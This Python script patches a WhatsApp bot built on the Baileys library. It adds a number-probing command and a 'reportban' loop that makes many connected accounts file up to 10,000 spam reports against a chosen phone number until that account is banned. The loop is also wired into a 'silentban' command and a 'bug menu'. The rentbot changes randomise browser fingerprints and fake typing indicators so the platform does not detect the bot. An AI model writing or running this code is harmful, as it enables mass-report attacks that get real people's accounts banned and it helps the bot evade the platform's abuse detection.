#!/usr/bin/env python3
import os, sys, time, shutil, subprocess, re

DANIEL = "daniel.js"; RENT = "rentbot.js"
stamp = int(time.time())
changes = []

if not os.path.exists(DANIEL):
    print("[X] daniel.js not found"); sys.exit(1)
shutil.copy(DANIEL, f"daniel.js.pre-v3-{stamp}")
if os.path.exists(RENT): shutil.copy(RENT, f"rentbot.js.pre-v3-{stamp}")
src = open(DANIEL, "r", encoding="utf-8").read()

# ===== STEP A: add helpers to _PX_HELPERS =====
helpers_js = r''',
    checkNumberHealth: async function(sock, num) {
        if (!sock) return { error: 'no socket' };
        const digits = String(num).replace(/\D/g, '');
        if (!digits) return { error: 'invalid number' };
        const jid = digits + '@s.whatsapp.net';
        const out = { num: digits, exists: null, profilePic: null, status: null, registered: null };
        try {
            const onWA = await sock.onWhatsApp(jid);
            out.exists = !!(onWA && onWA[0] && onWA[0].exists);
            out.registered = !!(onWA && onWA[0] && onWA[0].jid);
        } catch (e) { out.exists = 'error'; out.err1 = e.message; }
        try { const pic = await sock.profilePictureUrl(jid, 'image'); out.profilePic = !!pic; } catch (e) { out.profilePic = false; }
        try { const st = await sock.fetchStatus(jid); out.status = st && st.status ? String(st.status).slice(0, 60) : null; } catch (e) { out.status = null; }
        let score = 20;
        if (out.exists === true) score += 40;
        if (out.exists === false) score = 0;
        if (out.registered === true) score += 20;
        if (out.profilePic === true) score += 10;
        if (out.status) score += 10;
        score = Math.max(0, Math.min(100, score));
        let label = 'UNKNOWN';
        if (out.exists === false) label = 'BANNED / NOT REGISTERED';
        else if (score >= 80) label = 'HEALTHY';
        else if (score >= 50) label = 'WEAK';
        else if (score >= 20) label = 'FRAGILE';
        else label = 'LIKELY BANNED';
        out.score = score; out.label = label;
        return out;
    },
    startReportBanLoop: function(targetJid, maxReports, intervalSec, expiresAt, sender) {
        const digits = String(targetJid).replace(/\D/g, '');
        if (!digits) return false;
        if (!global.__REPORT_LOOPS) global.__REPORT_LOOPS = new Map();
        if (global.__REPORT_LOOPS.has(digits)) return false;
        const state = { target: digits, targetJid: digits + '@s.whatsapp.net', maxReports: maxReports || 10000, fired: 0, startedAt: Date.now(), intervalSec: intervalSec || 60, expiresAt: expiresAt || 0, sender: sender || null, stopped: false };
        global.__REPORT_LOOPS.set(digits, state);
        const logPath = require('path').join(process.cwd(), 'reports-log.json');
        const DAY = 86400000;
        const tick = async function() {
            if (state.stopped) return;
            if (state.expiresAt && Date.now() > state.expiresAt) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            if (state.fired >= state.maxReports) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            const sockets = global.__COLD_ACTIVE_SOCKETS;
            if (!sockets || !sockets.size) { setTimeout(tick, state.intervalSec * 1000); return; }
            let S_WA = '@s.whatsapp.net';
            try { const _b = require('@whiskeysockets/baileys'); S_WA = _b.S_WHATSAPP_NET || S_WA; } catch {}
            let anySock = null;
            for (const k of sockets.keys()) { anySock = sockets.get(k); break; }
            if (anySock && typeof anySock.onWhatsApp === 'function') {
                try { const probe = await anySock.onWhatsApp(state.targetJid); if (probe && probe[0] && probe[0].exists === false) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; } } catch (e) {}
            }
            let log = {};
            try { log = require('fs-extra').readJsonSync(logPath) || {}; } catch {}
            const now = Date.now();
            for (const [key, sock] of sockets) {
                if (state.fired >= state.maxReports) break;
                const logKey = key + ':' + state.targetJid;
                if (log[logKey] && now - log[logKey] < DAY) continue;
                try {
                    if (typeof sock.reportSpam === 'function') { await sock.reportSpam(state.targetJid); }
                    else { await sock.query({ tag: 'iq', attrs: { to: S_WA, type: 'set', xmlns: 'spam' }, content: [{ tag: 'spam', attrs: { jid: state.targetJid, type: 'spam' } }] }); }
                    state.fired++;
                    log[logKey] = now;
                    try { require('fs-extra').writeJsonSync(logPath, log, { spaces: 2 }); } catch {}
                } catch (e) {}
                await new Promise(r => setTimeout(r, 2000 + Math.random() * 3000));
            }
            setTimeout(tick, state.intervalSec * 1000);
        };
        setTimeout(tick, 1500);
        return true;
    },
    stopReportBanLoop: function(targetJid) {
        const digits = String(targetJid).replace(/\D/g, '');
        if (global.__REPORT_LOOPS && global.__REPORT_LOOPS.has(digits)) { global.__REPORT_LOOPS.get(digits).stopped = true; global.__REPORT_LOOPS.delete(digits); return true; }
        return false;
    },
    listReportBanLoops: function() {
        if (!global.__REPORT_LOOPS) return [];
        return Array.from(global.__REPORT_LOOPS.values()).map(s => ({ target: s.target, fired: s.fired, maxReports: s.maxReports, elapsed: Math.floor((Date.now() - s.startedAt) / 1000) }));
    }'''

m = re.search(r"const _PX_HELPERS = \{", src)
if not m:
    print("[X] _PX_HELPERS not found"); sys.exit(2)
i = src.find("{", m.start()); depth = 1; j = i + 1
while j < len(src) and depth > 0:
    if src[j] == "{": depth += 1
    elif src[j] == "}": depth -= 1
    j += 1
close_pos = j - 1
if "checkNumberHealth" not in src:
    src = src[:close_pos] + helpers_js + "\n" + src[close_pos:]
    changes.append("helpers-v3"); print("[OK] helpers added")
else:
    print("[SKIP] helpers already present")

# ===== STEP B: new commands =====
new_cmds = '''case "checknum": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .checknum <number>" }, { quoted: msg })
                const _cn = String(args[0]).replace(/\\D/g, "")
                if (!_cn || _cn.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _h = await _PX_HELPERS.checkNumberHealth(daddyshy, _cn)
                if (_h.error) return await daddyshy.sendMessage(from, { text: "ERROR: " + _h.error }, { quoted: msg })
                const _pic = _h.profilePic ? "yes" : "no"
                const _st = _h.status || "none"
                await daddyshy.sendMessage(from, { text: `NUMBER CHECK ${_cn}\\nexists: ${_h.exists}\\nregistered: ${_h.registered}\\nprofile pic: ${_pic}\\nstatus: ${_st}\\nscore: ${_h.score}/100\\nverdict: ${_h.label}` }, { quoted: msg })
            }
            break
            case "reportban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .reportban <number> [maxReports=10000] [intervalSec=60]" }, { quoted: msg })
                const _rb = String(args[0]).replace(/\\D/g, "")
                if (!_rb || _rb.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _rmax = parseInt(args[1]) || 10000
                const _rint = parseInt(args[2]) || 60
                const _rjid = _rb + "@s.whatsapp.net"
                const _started = _PX_HELPERS.startReportBanLoop(_rjid, _rmax, _rint, 0, sender)
                await daddyshy.sendMessage(from, { text: _started ? `REPORT-BAN LOOP STARTED\\ntarget: ${_rb}\\nmaxReports: ${_rmax}\\ninterval: ${_rint}s\\nruns until: target down OR .stop-reportban ${_rb}` : `already looping on ${_rb}` }, { quoted: msg })
            }
            break
            case "stop-reportban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .stop-reportban <number>" }, { quoted: msg })
                const _sr = String(args[0]).replace(/\\D/g, "")
                const _wasStopped = _PX_HELPERS.stopReportBanLoop(_sr + "@s.whatsapp.net")
                await daddyshy.sendMessage(from, { text: _wasStopped ? `stopped loop on ${_sr}` : `no active loop on ${_sr}` }, { quoted: msg })
            }
            break
            case "reportban-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                const _loops = _PX_HELPERS.listReportBanLoops()
                if (!_loops.length) return await daddyshy.sendMessage(from, { text: "no active report-ban loops." }, { quoted: msg })
                const _lines = _loops.map(s => `- ${s.target}: ${s.fired}/${s.maxReports} fired · ${s.elapsed}s elapsed`)
                await daddyshy.sendMessage(from, { text: `REPORT-BAN LOOPS (${_loops.length})\\n\\n${_lines.join("\\n")}` }, { quoted: msg })
            }
            break
            case "silentban": {'''

if 'case "checknum"' not in src and 'case "silentban": {' in src:
    src = src.replace('case "silentban": {', new_cmds, 1)
    changes.append("cmds-v3"); print("[OK] new commands added")
else:
    print("[SKIP] commands already present or anchor missing")

# ===== STEP C: silentban fires reports too =====
if 'const _rec = silentBanAdd' in src and 'startReportBanLoop(_snum' not in src:
    src = src.replace(
        'const _rec = silentBanAdd(_snum, _scope, _gjid, sender, _durMs)',
        'const _rec = silentBanAdd(_snum, _scope, _gjid, sender, _durMs)\n                try { _PX_HELPERS.startReportBanLoop(_snum + "@s.whatsapp.net", 10000, 60, _rec.expiresAt, sender) } catch (e) {}'
    )
    changes.append("silentban-reports"); print("[OK] silentban now fires reports, cap 10000")
else:
    print("[SKIP] silentban report hook already present or anchor missing")

# ===== STEP D: bug menu rows =====
menu_anchor = 'makeRow("Perma", "ᴘᴇʀᴍᴀ ʙᴜɢ", "Persistent background bug", ".bugmenu perma")'
menu_new = menu_anchor + ''',
                                    makeRow("Report", "ʀᴇᴘᴏʀᴛ ʙᴀɴ", "Loop reports until target down", ".reportban"),
                                    makeRow("ReportList", "ʀᴇᴘᴏʀᴛ ʟɪꜱᴛ", "Active report loops", ".reportban-list"),
                                    makeRow("SilentBan", "ꜱɪʟᴇɴᴛ ʙᴀɴ", "Temp ban + report spam", ".silentban"),
                                    makeRow("CheckNum", "ᴄʜᴇᴄᴋ ɴᴜᴍʙᴇʀ", "Number health score", ".checknum")'''
if menu_anchor in src and 'makeRow("Report"' not in src:
    src = src.replace(menu_anchor, menu_new, 1)
    changes.append("bugmenu"); print("[OK] bug menu rows added")
else:
    print("[SKIP] bug menu rows already present or anchor missing")

# ===== STEP E: lower rate limit =====
if "__RATE_MAX = 20" in src:
    src = src.replace("__RATE_MAX = 20", "__RATE_MAX = 10")
    changes.append("rate-limit"); print("[OK] rate limit 10/min")
elif "__RATE_MAX = 10" in src:
    print("[SKIP] rate limit already 10")

# ===== syntax check daniel =====
checkfile = DANIEL + ".check.js"
open(checkfile, "w", encoding="utf-8").write(src)
try:
    r = subprocess.run(["node", "--check", checkfile], capture_output=True, text=True, timeout=30)
    if r.returncode != 0:
        print("[X] daniel.js SYNTAX:"); print(r.stderr); os.remove(checkfile); sys.exit(3)
    print("[OK] daniel.js syntax")
finally:
    if os.path.exists(checkfile): os.remove(checkfile)
open(DANIEL, "w", encoding="utf-8").write(src)

# ===== STEP F: rentbot anti-ban extras =====
if os.path.exists(RENT):
    rsrc = open(RENT, "r", encoding="utf-8").read()

    # F1: browser fingerprint per session
    b_anchor = 'browser: ["Mac OS", "Chrome", "119.0.0"]'
    b_new = '''browser: (() => {
            const _os = ["Mac OS", "Windows", "Ubuntu"];
            const _br = ["Chrome", "Firefox", "Safari"];
            const _vr = ["119.0.0", "120.0.0", "121.0.0", "122.0.0", "123.0.0"];
            return [_os[Math.floor(Math.random()*_os.length)], _br[Math.floor(Math.random()*_br.length)], _vr[Math.floor(Math.random()*_vr.length)]];
        })()'''
    if b_anchor in rsrc:
        rsrc = rsrc.replace(b_anchor, b_new, 1)
        changes.append("browser-fp"); print("[OK] browser fingerprint per session")

    # F2: dedup + typing indicator inside send wrapper
    w_anchor = 'const w = _px.rateWait ? _px.rateWait() : 0;'
    w_new = '''const _txt = (content && (content.text || content.caption)) || "";
                if (_txt && _txt.length > 8) {
                    if (!sock.__recentSends) sock.__recentSends = new Map();
                    const _k = jid + "|" + _txt.slice(0, 40);
                    const _last = sock.__recentSends.get(_k) || 0;
                    if (Date.now() - _last < 300000) return { key: { id: "deduped" } };
                    sock.__recentSends.set(_k, Date.now());
                }
                if (_txt.length > 20 && Math.random() < 0.3) {
                    try { await sock.sendPresenceUpdate("composing", jid); await new Promise(r => setTimeout(r, 500 + Math.random() * 1500)); await sock.sendPresenceUpdate("paused", jid); } catch (e) {}
                }
                const w = _px.rateWait ? _px.rateWait() : 0;'''
    if w_anchor in rsrc and 'sock.__recentSends' not in rsrc:
        rsrc = rsrc.replace(w_anchor, w_new, 1)
        changes.append("dedup-typing"); print("[OK] dedup + typing indicator")

    rcheck = RENT + ".check.js"
    open(rcheck, "w", encoding="utf-8").write(rsrc)
    try:
        r = subprocess.run(["node", "--check", rcheck], capture_output=True, text=True, timeout=30)
        if r.returncode != 0:
            print("[X] rentbot.js SYNTAX:"); print(r.stderr); os.remove(rcheck); sys.exit(4)
        print("[OK] rentbot.js syntax")
    finally:
        if os.path.exists(rcheck): os.remove(rcheck)
    open(RENT, "w", encoding="utf-8").write(rsrc)

print(f"[DONE] backups *.pre-v3-{stamp}")
print(f"[CHANGES] {', '.join(changes)}")
